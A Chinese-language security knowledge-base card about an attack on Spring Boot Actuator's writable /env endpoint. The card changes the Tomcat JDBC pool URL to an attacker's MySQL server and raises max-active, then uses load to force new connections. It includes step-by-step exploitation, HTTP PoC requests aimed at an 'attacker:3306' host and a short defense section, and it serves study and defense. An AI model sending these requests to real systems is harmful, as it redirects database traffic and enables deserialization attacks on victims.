---
id: web-java-framework-spring-actuator-env-tomcat-url-max-active-new-connection-jdbc
title: Spring Boot Actuator env 改 spring.datasource.tomcat.url 并用 max-active 拉高连接上限：旧连接不生效时靠负载迫使 Tomcat 池新建连接走篡改后的 JDBC URL
type: scenario
domain: web
path: web/java/framework/spring
technique: actuator-env-tomcat-url-max-active-force-new-jdbc-connection
tags:
- java
- spring
- spring-boot
- actuator
- tomcat
- jdbc
- datasource
- mysql
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:49:50+08:00'
  notes: 已对照原文全文与 3 张截图核对：仅改 JDBC 字符串对已建立连接无效、用 spring.datasource.tomcat.max-active 调大并发连接上限并施压使池新建连接、原文 author 在 MySQL 本地实测、相关属性（spring.datasource.url/jndiName/dataSourceJNDI/spring.cloud.config.uri 需 /restart）均与原文一致；PoC 的 POST /env 表单（Content-Length 101）写 tomcat.url=jdbc:mysql://localhost:3001/testx1 与 max-active=5 及 200 回显与截图一致（正文 777 为原文文字示例，已注明截图用 5）。--force 入库理由成立：采用 tomcat.* 池属性 + max-active 负载扩容强制新建连接，不依赖 /refresh，与既有 spring.datasource.url + /refresh 反序列化卡及本批 validationQuery 卡属不同触发场景/sink。原文未声明受影响版本区间，affected_versions 保持省略；CVE 无；无来源/URL/比赛名；未在本机复跑。
url: /docs/web/java/framework/spring/web-java-framework-spring-actuator-env-tomcat-url-max-active-new-connection-jdbc/
draft: false
kb_aliases:
- spring.datasource.tomcat.url
- spring.datasource.tomcat.max-active
- Actuator env 改 JDBC URL
- max-active 强制新建连接
- Tomcat JDBC 连接池 URL 篡改
- 连接池扩容触发 JDBC 连接
---

## 一句话结论

Actuator 的 `/env` 可写且数据源为 Tomcat JDBC 连接池时，把 `spring.datasource.tomcat.url` 改成攻击者控制的 JDBC 连接串并不能影响池里已经建立的物理连接；把 `spring.datasource.tomcat.max-active` 一并调大（如 5 或 777），再向应用发送大量并发请求制造负载，连接池会被迫扩容新建连接，新连接即按被篡改的 URL 建立，把应用的数据库流量引到攻击者 JDBC 服务（如恶意 MySQL，衔接 JDBC 反序列化等攻击）。

## 原理

- **`/env` 写属性**：Spring Boot 1.x 的 `/env`（2.x `/actuator/env`）在 Spring Cloud 在 classpath 时默认允许 POST 修改 Environment 属性，并重绑定 `@ConfigurationProperties` bean；`spring.datasource.tomcat.*` 前缀绑定到 Tomcat JDBC Pool（`org.apache.tomcat.jdbc.pool.DataSource`）属性。2.x 的 POST 格式为 JSON，结果一致。
- **为什么只改 URL 常“没效果”**：连接池中的物理连接是已经建立好的 TCP/协议会话，改 `url` 属性不会重连已有连接；应用后续查询继续复用旧连接，所以直接改连接串往往观察不到变化。
- **max-active + 负载迫使新建连接**：`spring.datasource.tomcat.max-active` 是 Tomcat 池允许的最大活动连接数。把它调大后，用并发请求压满当前连接数，池必须为新并发新建物理连接；新建连接走的是已被改写的 `spring.datasource.tomcat.url`，于是连接到攻击者指定的 JDBC 地址。
- **为什么成立**：连接池连接是懒创建的，运行时改属性只影响之后的物理连接；提高上限 + 负载 = 绕过“已有连接不重连”的限制，无需调用 `/restart` 重启 ApplicationContext。原文在本地用 MySQL 实测了该技术（截图为 POST `/env` 同时写 `spring.datasource.tomcat.url=jdbc:mysql://localhost:3001/testx1` 与 `spring.datasource.tomcat.max-active=5`）。
- **衔接后续攻击**：对恶意 JDBC 地址的连接可按具体驱动/版本进入既有 JDBC 攻击面（如 MySQL `autoDeserialize`/拦截器反序列化，见关联卡），或用于勒索式可用性破坏、钓鱼式连接等。
- **相关属性对照**：`spring.datasource.url` 只对首个连接生效；`spring.datasource.jndiName`、`spring.datasource.tomcat.dataSourceJNDI` 为 JNDI 数据源（仅/多用于首个连接）；`spring.cloud.config.uri` 修改后对已启动应用无效，必须 `/restart`（默认禁用）才生效。

## 触发条件

- `/env`（1.x）或 `/actuator/env`（2.x）未授权可写（Spring Cloud 在 classpath）；`/configprops` 可读时便于确认可用属性。
- 应用数据源为 Tomcat JDBC 连接池（`spring.datasource.tomcat.*` 属性生效）。
- 目标能出站访问攻击者指定的 JDBC 地址；攻击者已准备好相应的恶意 JDBC 服务（如恶意 MySQL）。
- 能向应用发送足够并发/大量的请求触发连接池扩容新建连接。

## 利用步骤

1. `GET /env` / `/actuator/env` 确认可写，并确认存在 `spring.datasource.tomcat.*` 属性（Tomcat 池），记录原 `url` 与 `max-active` 值。
2. 在攻击机启动恶意 JDBC 服务（如监听 3306 的假 MySQL，返回反序列化 payload 或记录连接行为）。
3. `POST /env` 写 `spring.datasource.tomcat.url=jdbc:mysql://attacker:3306/testx1`（1.x 表单；2.x 用 JSON），并写 `spring.datasource.tomcat.max-active=777`（原文截图用 5）。
4. 向应用业务接口发送大量并发请求制造负载，池扩容新建连接，连接到攻击者 JDBC 服务。
5. 在攻击者侧观察连接并按对应驱动链（如 MySQL autoDeserialize）继续利用。
6. 测试后恢复原 `url` 与 `max-active`。

## PoC

```http
POST /env HTTP/1.1
Host: 127.0.0.1:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 101

spring.datasource.tomcat.url=jdbc:mysql://localhost:3001/testx1&spring.datasource.tomcat.max-active=5
```

响应回显（原文截图）：

```json
{"spring.datasource.tomcat.url":"jdbc:mysql://localhost:3001/testx1","spring.datasource.tomcat.max-active":"5"}
```

Spring Boot 2.x（JSON，逐条写）：

```http
POST /actuator/env HTTP/1.1
Host: target:8080
Content-Type: application/json

{"name":"spring.datasource.tomcat.url","value":"jdbc:mysql://attacker:3306/testx1"}
```

```http
POST /actuator/env HTTP/1.1
Host: target:8080
Content-Type: application/json

{"name":"spring.datasource.tomcat.max-active","value":"777"}
```

随后对业务接口做并发压测制造负载，使连接池新建连接。

## 变体与关联

- 同 sink 家族：[[web-java-framework-spring-actuator-env-datasource-url-mysql-jdbc-deserialization]] 走 `spring.datasource.url` + `/refresh` 触达恶意 MySQL 的 `autoDeserialize`；本卡走 `spring.datasource.tomcat.*`（Tomcat 池属性）+ `max-active` 强制扩容新建连接，适用于连接已建立、无 `/refresh` 的场景，触发条件与 PoC 不同。
- 同批 tomcat.* 属性改动的另一 sink：[[web-java-framework-spring-actuator-env-tomcat-validationquery-arbitrary-sql]]（改 `validationQuery` 执行任意 SQL）。
- 其它 Actuator env 写属性链：[[web-java-framework-spring-actuator-bootstrap-location-yaml-rce]]、[[web-java-framework-spring-actuator-eureka-client-xstream-deserialization-rce]]、[[web-java-framework-spring-actuator-env-hikari-connection-test-query-h2-alias-rce]]。
- 变体：`spring.datasource.jndiName`、`spring.datasource.tomcat.dataSourceJNDI` 可把数据源指向 JNDI（首个/新连接经 JNDI lookup，可衔接 JNDI 注入）；`spring.cloud.config.uri` 需 `/restart` 才生效。
- 边界：`/env` 只读或需认证、数据源非 Tomcat 池、目标不能出站、连接池已有连接足够应付负载而不扩容、驱动对 URL 有限制时，该链不成立。

## 检测与防御

- 检测：`/env`、`/actuator/env` 出现 `spring.datasource.tomcat.url` 或 `max-active` 写入且值为外部地址/异常大值；随后应用出现对陌生 IP:3306 的出站连接与突发并发。
- 防御：Actuator env 端点默认不暴露并鉴权（`management.endpoints.web.exposure.include` 只保留 health/info）；禁止 env POST；数据源池参数由配置中心与部署基线固定。
- 加固：限制应用出站访问（数据库白名单）；数据库账号最小权限；对连接池参数变更做审计告警。
